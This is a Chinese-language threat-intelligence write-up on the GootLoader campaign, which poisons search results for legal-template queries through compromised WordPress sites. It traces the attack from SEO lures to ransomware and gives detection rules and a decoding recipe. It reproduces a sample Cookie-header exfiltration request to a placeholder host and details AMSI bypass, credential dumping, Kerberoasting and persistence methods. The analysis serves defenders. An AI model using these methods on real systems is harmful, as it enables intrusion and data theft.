# [事件] GootLoader 入侵千余WordPress站点法律模板SEO投毒攻击

* **攻击类型**：搜索引擎投毒（SEO Poisoning）与伪装文档归档载荷投递（ZIP 内嵌混淆 JScript 经 `wscript.exe` / `cscript.exe` 及 PowerShell 持久化投递勒索软件）
* **活跃时间与地区**：2020–2026 年（Mandiant 自 2021 年起持续追踪，2024 年 3 月、6 月及 8 月监测到编码与载荷演进；FBI IC3 于 2026 年 11 月 16 日发布 FLASH 预警） · 欧美及全球多行业（2025–2026 年重点锁定美国及英联邦地区执业律师、企业内部法务、律所合伙人、诉讼与隐私团队、法务运营、总法律顾问及法律科技决策者） · 截至 2026 年 10 月 FBI 统计：已确认超过 1,000 个被入侵 WordPress 站点（`1,000+`）与 216 个由 GootLoader 管理员控制的域名，累计导致超过 2,800 万美元（`>$28 million`）勒索软件赎金支付
* **涉事软件与样本**：
  * **恶意家族与威胁组织**：`GOOTLOADER`（别名 `SLOWPOUR`、`Gootkit Loader`）；关联经济动机威胁团伙 `UNC2565`；内嵌 PowerShell 组件 `GOOTLOADER.POWERSHELL`；后续载荷包括历史 `.NET` 启动器 `FONELAUNCH`（写入注册表）、2024 年中起改用的以重命名 `rundll32.exe` 副本执行的恶意 DLL、后门 `CLEANBOOST`，以及横向渗透后的勒索软件部署。
  * **伪装载体与文件名**：高度贴合受害者搜索词的 `.zip` 归档与内部同名 `.js` 脚本（如 `Legal_document_example_search_94721.zip` 与 `legal document example search 90126.js`），一阶段将混淆代码藏入开源 JS 库外壳中；二阶段释放至 `C:\Users\%USERNAME%\AppData\Roaming\<RANDOM_DIRECTORY>\<HARD_CODED_FILE_NAME>`（先写为 `.dat` 或 `.log` 并填充 40–60 MB 垃圾字符，再重命名为 `.js`）；持久化计划任务采用商业主题命名（如 `Regulatory Communication`、`Motivated Operations`）及 8.3 短文件名（`<SECOND_STAGE_8.3_FILENAME>~1.JS`）。
  * **基础设施与外传通道**：1,000+ 被入侵 WordPress 站点、216 个运营者控制域名、流量分发系统（TDS）及 `xmlrpc.php` 探测/滥用；备选云端数据外传通道包含 `bashupload.com`。（注：两份原始权威报告均未披露具体文件 SHA-256/MD5 哈希，亦未挂载本地样本。）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：WordPress 批量入侵与长尾法律关键词 SEO 投毒

* **行为序列与强迫交互**：
  1. **批量扫描与站点失陷**：GootLoader 管理员扫描互联网上的 WordPress 站点以寻找标准接口 `xmlrpc.php`（常用于凭据暴力破解），并利用窃取的凭据渗透存在漏洞的插件与主题，进而篡改站点内容。
  2. **多通道注入与 SEO 操纵**：攻击者通过向被黑 WordPress 站点注入文章、滥用 XML-RPC、新建 REST 路由、滥用 WordPress 评论路径及修改 JavaScript，在合法网站上构建大量看似“法律或商业资料”的伪装页面，并植入隐藏关键词链接与互链（Backlinks）以拉升搜索引擎权重。
  3. **低竞争长尾词精准卡位**：2020–2026 年间，攻击者专挑搜索量较低、竞争度小的特定关键词短语（例如特定司法辖区的合同条款、商业协议、集体谈判协议、法律定义等），使受控投毒页面在搜索引擎结果中与权威合法法律资源并列展示。2025–2026 年进一步演进为重点针对美国法律从业者与法律科技采购决策者的地理围栏定向。
* **真实诱骗原话 / 界面文案**：

> **【被黑 WordPress 站点植入的隐藏关键词外链 HTML 片段（FBI IC3 披露实样）】**
> * `id=”aaeetce”><ul><li><a href=”2022/12/13/zoning-government-definition/index.html”`
>
> **【GootLoader 批量投毒使用的长尾法律与商业检索词实样（FBI IC3 披露部分清单）】**
> * `"Zoning Government Definition"`（政府分区定义）
> * `"York Region Police Requirements"`（约克区警局招录要求）
> * `"Wyoming Bule Sky Laws"`（怀俄明州蓝天法〔含拼写错误 Bule〕）
> * `"With Armour Legal"`（With Armour 法律事务）
> * `"Will Uk Abolish Inheritance Tax"`（英国是否会废除遗产税）
> * `"Why Should Legal Drinking Age Be 21"`（为何法定饮酒年龄应为 21 岁）
> * `"Why is It agasint the Law to Drive without Shoes"`（为何赤脚驾驶违法）
> * `"Who Pays for legal Fees Election"` / `"Which of the Following Best Describes the Concept of Legal Jurisdiciton"` / `"Where is My legal Point of Discharge"` / `"When Was Divorce Legalized in Korea"`

#### 阶段 2：TDS 流量过滤与伪造论坛文档下载引流

* **行为序列与强迫交互**：
  1. **流量分发系统（TDS）环境甄别**：当访客点击搜索结果进入被入侵 WordPress 站点时，GootLoader 内嵌的流量分发系统（TDS）依据访客国家/地区（地理围栏）、HTTP Referer（是否来自搜索引擎）、Cookie 及 IP 地址进行实时过滤，过滤掉管理员或安全爬虫，仅向符合目标画像的真实受害者展示投毒诱饵内容。
  2. **伪装论坛问答与同名文档诱骗**：2020–2021 年起采用模拟论坛页面呈现，2024 年 3 月 Mandiant 捕获的被黑网页仍伪装为与受害者检索主题高度相关的法律/商业文档讨论页，并在页面中提供下载链接。
  3. **诱导下载高仿真命名压缩包**：被诱骗用户点击下载后，浏览器获得一个 `.zip` 压缩包；压缩包与内部唯一文件均采用与受害者原始搜索关键词高度一致的命名（如 `Legal_document_example_search_94721.zip`），令受害者误以为其就是所需的合同或法律范本。
* **真实诱骗原话 / 界面文案**：

> **【伪造论坛下载页与高仿真归档文件名（Mandiant / FBI 原文实样与转述）】**
> * 压缩包及内含文件直接复用受害者检索词命名，例如 `Legal_document_example_search_94721.zip` 及 `legal document example search 90126.js`。
>
> **【原文转述话术】**
> * 攻击者在被入侵的 WordPress 网页上伪造看似提供与受害者检索主题（如法律要求、商业协议、合同范本）直接相关信息的页面或模拟论坛帖子，诱导用户下载所附归档文件以获取目标文档。

#### 阶段 3：诱导解包并双击执行内嵌混淆 JScript（`WScript.exe`）

* **行为序列与强迫交互**：
  1. **绕过表面文档期待的载荷替换**：受害者打开下载的 `.zip` 归档时，其中并不存在真正的 `.pdf` 或 `.docx` 合同文件，而是一个几乎同名但扩展名为 `.js` 的 JScript 文件（若系统默认隐藏已知文件扩展名则更具迷惑性）。
  2. **利用“开源 JS 库外壳”混杂静态特征**：该一阶段 `.js` 文件通常借用开源合法 JavaScript 库文件（如嵌入合法库结构），将经过高度混淆的 `GOOTLOADER` 恶意代码藏匿于其中，以规避静态特征匹配。
  3. **用户双击触发 Windows Script Host 执行**：受害者在 Windows 资源管理器（`explorer.exe`）预览或解压该 ZIP 到临时目录后双击 `.js` 文件，系统自动调用 `C:\Windows\System32\WScript.exe` 解释执行，典型路径形如：
     `C:\Users\<User>\AppData\Local\Temp\Legal_document_example_search_94721.zip\legal document example search 90126.js` 或 `C:\Users\<User>\AppData\Local\Temp\fd3d6123-433a-4efb-a123-c43af0fa2f29_Legal_document_example_search(94721).zip.a58\legal_document_example_search(90126).js`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：二阶段大体积脚本落地、计划任务持久化与隐蔽 Cookie 外传

* **行为序列与强迫交互**：
  1. **二阶段载荷解码与 40–60 MB 垃圾填充绕过**：一阶段 `.js` 脚本解码内嵌的二阶段脚本，将其写入硬编码路径 `C:\Users\%USERNAME%\AppData\Roaming\<RANDOM_DIRECTORY>\<HARD_CODED_FILE_NAME>`，初始扩展名为 `.dat` 或 `.log`，并刻意填充 `40–60 MB` 无效垃圾字符膨胀文件体积（以绕过按文件大小限制扫描的安全产品），随后将其重命名为 `.js`。
  2. **伪装商业主题的计划任务持久化**：恶意脚本创建在每次用户登录时触发的计划任务，任务名称硬编码为看似正常的企业业务术语（例如 `"Regulatory Communication"` 或 `"Motivated Operations"`），执行动作设置为 `wscript <SECOND_STAGE_8.3_FILENAME>.JS`（使用 Windows 8.3 短文件名格式 `<6字符>~1.JS`）。
  3. **WScript → CScript → PowerShell 链式唤醒**：计划任务（`svchost.exe`）触发 `wscript.EXE` 运行二阶段 `.js`，随后转交 `cscript.exe` 执行并解码启动内嵌的 `GOOTLOADER.POWERSHELL` 脚本。
  4. **主机侦察与加盐 Gzip-Cookie 隐蔽外传**：`GOOTLOADER.POWERSHELL` 进入 `while` 循环，从硬编码的 10 个 C2 URL 中随机挑选 1 个调用 `c2_connect` 函数；先采集操作系统与环境变量（后缀空）、正在运行的进程（后缀 `1`）、桌面运行中应用（后缀 `2`）、桌面文件/快捷方式/文件夹（后缀 `3`）及本地磁盘已用空间（后缀 `4`），在 2024 年 6 月后版本中先使用 `gzip` 压缩并在首尾拼接硬编码字节 `<bytes><gzip-Data><bytes>`，再进行 Base64 编码，最后连同硬编码主机唯一标识 `$unique_id`（如 `1234567890`）塞入 HTTP `GET` 请求的 `Cookie` 头发送至 C2。
  5. **延迟响应与无文件/DLL 二次投放**：若 C2 返回的响应中包含匹配的 `$unique_id`（部分案例中响应延迟长达数小时），`GOOTLOADER.POWERSHELL` 即通过 `Invoke-Expression` 执行下发指令；早期投放写入注册表的 `.NET` 启动器 `FONELAUNCH`，自 2024 年中起改为投放恶意 DLL 并使用重命名后的 `rundll32.exe` 副本加载执行（部分样本关联 `CLEANBOOST` 后门）。
* **真实诱骗原话 / 界面文案**：

> **【持久化计划任务伪装业务名称（Mandiant 披露硬编码实样）】**
> * `"Regulatory Communication"`（监管沟通）
> * `"Motivated Operations"`（动力运营）

#### 阶段 5：防御规避、凭据收割、横向渗透与勒索软件部署

* **行为序列与强迫交互**：
  1. **防御规避与提权**：FBI IC3（2026 年 11 月 FLASH）披露后续阶段活动包括：内存修补 `AmsiScanBuffer` 瘫痪 AMSI 检测（T1562.001）、利用 `Assembly.Load` 反射加载托管载荷（T1620）、进程注入与进程镂空（T1055 / T1055.012）、通过模拟带尾随空格的 `C:\Windows ` 受信任路径配合复制的 `easinvoker.exe` 实施 DLL 旁加载与 UAC 绕过（T1548.002 / T1574.002 / T1036.005–006）。
  2. **内网侦察与凭据窃取**：使用 SharpHound 枚举 AD 域信任、域账户、SPN 与计算机（T1482 / T1087.002 / T1018），探测 445 与 5985 端口；通过导出注册表 `HKLM\SAM`、`SYSTEM` 与 `SECURITY` 蜂巢获取凭据（T1003.002 / T1003.004），并实施 Kerberoasting 提取 `$krb5tgs$` 服务票据（T1558.003）与 Pass-the-Hash（T1550.002）。
  3. **多通道横向移动与数据外传**：滥用有效账户通过 WMI、WinRM（`Invoke-Command`，TCP 5985）与 SMB `C$` 共享及临时服务实施横向移动；采用多路复用反向代理（定制类 RC4 与 XOR 加密信道）进行内网穿透；除 C2 外亦曾利用 `bashupload.com` 进行云端数据外传（T1567.002），清理临时脚本、服务与 UAC 痕迹（T1070.004），最终部署勒索软件或实施数据敲诈。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **一阶段与二阶段进程执行树（Mandiant 实证记录）**：

```text
# 第一阶段用户双击解压执行：
explorer.exe
  ↳ "C:\Windows\System32\WScript.exe" "C:\Users\%USERNAME%\AppData\Local\Temp\<ZIP_FILE_NAME>.zip\<JS_FILE_NAME>.js"

# 第二阶段计划任务持久化与链式拉起：
svchost.exe (Scheduled Task)
  ↳ "C:\WINDOWS\system32\wscript.EXE" <SECOND_STAGE_8.3_FILENAME>~1.JS
    ↳ "C:\Windows\System32\cscript.exe" "<SECOND_STAGE_8.3_FILENAME>~1.JS"
      ↳ powershell
```

* **2024 年 6 月后 `GOOTLOADER.POWERSHELL` HTTP Cookie 外传报文格式（含首尾字节混淆的 Gzip+Base64 数据）**：

```http
GET / HTTP/1.1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36
Cookie: 1234567890=DwxFwXG9220+H4sIAAAAAAAEAJVVW2+bMBT+K6C9bNKKcmvSLk8UnMQdxsh2kk5CIJa4LSvBCOhN4sfPJqEhTZVuD1x8zufDuXyfMR1nTgGhHsET6IDA+uF7ubjLo40dlVGlm55nm8xU9nnB88KHQD19M8sUwCci2sTpXaVb92IlkqjkrzAtyihJ3oXyV2+ANtiJitKLyvt5tpbLoNvvn48ueqPz3rB73h8MLkdtMBMiKRyxispYpCp+bZAIBwKXuSYCwb0oyjTacGkUm41IdxlM4oQXrYy02uBvMdvFRzu+vlwMvx1t02rzqc3L4aDf+/RzGHlzBkidN6LAnoIldLudOhbN+EoFWMbpWjwXfvFalHzT7/mrzdrgL7I+O4+feK5a28bRBrd1F/4eVulTIaa8JEKU74ez9VT6DCNgE7hQRNiuPJPNgoPZV/q1uTBD5TwuEWc8vbZ/+n/WD2e9rtExuhJu//wPtIMt0/mMdooEicJOsSvpuwAk8P2DHrpzdAVIiCehpLYFKMWEBoNKxymvW3IUunFICA127QxdVumqA+CGBYYc2NgAN2BsXJlsbFjIHhuLK6pu0nZN1SVflnSibrOxgag1Nrxf6lpKvOfIYE0yoUmsGWTAYnMCAhPZw0HbC23JaDiBsjCYljwZDrSJVFryqg01JNY80UaXGi15lkn1aZ3v2pSnj3HKa3A7kAMWwAmGbRMBC0ghdoPBbUd2qsWDI/mflM+h+5RW3pAfC0O651cOtPYz8R5/J/Gq0om5DBnGDg1tSFqKp7ISWUEtHWJ7Z2yVfZGlbNnfzLdZN4TfDbXSGUDeaWr5jG8yCfxXnEwxdCBlTZptbaF4lYtC3JZ7kZZRXmpITqwBFk1h+0h0hgmz5uwoAZsXD6XItjuMJH2odHWE2xiZ0D08SPb2kGATQXfanPNHsLqVjcCVofVHOFT/AoVSCQi7HxUbLlClP8s64/yg5ZguEQzeWqHtHFq3owFJ2TzL44Jr4ClKHuvT/S+grmmPmAYAABsMr3rFZrDa0g==;
12345678901=...; 12345678902=...; 12345678903=...; 12345678904=...
Host: example[.]com
Connection: Close
```

* **Mandiant 逆向解码配方（CyberChef）与 Google SecOps 检测规则（YARA-L）**：
  * **Cookie 载荷解码步骤**：先 `From_Base64('A-Za-z0-9+/=',true,false)`，再通过正则定位 `gzip` 魔术字节 `1F 8B` 至末尾 `00`（剥离运营者添加的前后混淆字节 `<bytes><gzip-Data><bytes>`），最后 `Gunzip()` 解压还原被外传的系统信息。
  * **关键检测规则特征**（`gootloader_js_extract` / `gootloader_second_stage_create` / `gootloader_task_create`）：监测 `explorer.exe` 向 `\Users\...\AppData\Local\Temp\...(.zip)...\.js` 释放文件、`wscript.exe` 在 `AppData\Roaming\` 写出 `>= 4,000,000` 字节（实际常膨胀至 40–60 MB）的 `.js/.log/.dat` 文件，以及计划任务命令行匹配 `(c|w)script(\.exe)?("|\s){1,3}[A-Z0-9]{6}~1\.js`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Finding Malware: Detecting GootLoader with Google Security Operations - Mandiant](https://security.googlecloudcommunity.com/community-blog-42/finding-malware-detecting-gootloader-with-google-security-operations-3915)
  * [FBI IC3 Cybersecurity Advisory 2026 on GootLoader (PDF)](https://www.ic3.gov/CSA/2026/261116.pdf)
